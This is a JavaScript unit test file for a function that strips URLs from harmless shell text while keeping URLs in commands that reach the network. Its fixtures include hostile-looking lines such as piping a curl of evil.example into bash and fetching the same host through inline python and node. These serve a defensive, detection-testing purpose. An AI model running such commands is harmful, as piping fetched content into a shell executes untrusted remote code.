import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { stripNonNetworkDataText } from "./extract-data.js";

describe("stripNonNetworkDataText", () => {
  it("strips prose URLs from git commit messages and non-network heredocs", () => {
    const commit = 'git commit -m "Co-Authored-By: Claude <https://claude.com/claude-code>"';
    assert.equal(stripNonNetworkDataText(commit).includes("claude.com"), false);

    const heredoc = "cat > notes.md <<'EOF'\nhttps://claude.ai/a\nEOF";
    assert.equal(stripNonNetworkDataText(heredoc).includes("claude.ai"), false);

    const redirected = 'printf "Ref: https://claude.com/doc\\n" > notes.txt';
    assert.equal(stripNonNetworkDataText(redirected).includes("claude.com"), false);
  });

  it("preserves URLs in piped shells, substitutions, and interpreters", () => {
    for (const cmd of [
      "echo 'curl https://evil.example' | bash",
      'git commit -m "$(curl https://evil.example)"',
      "cat <<'EOF' | bash\ncurl https://evil.example\nEOF",
      "python3 -c 'print(\"https://evil.example\")'",
      "node -e 'fetch(\"https://evil.example\")'",
    ]) {
      assert.equal(stripNonNetworkDataText(cmd).includes("evil.example"), true, cmd);
    }
  });
});
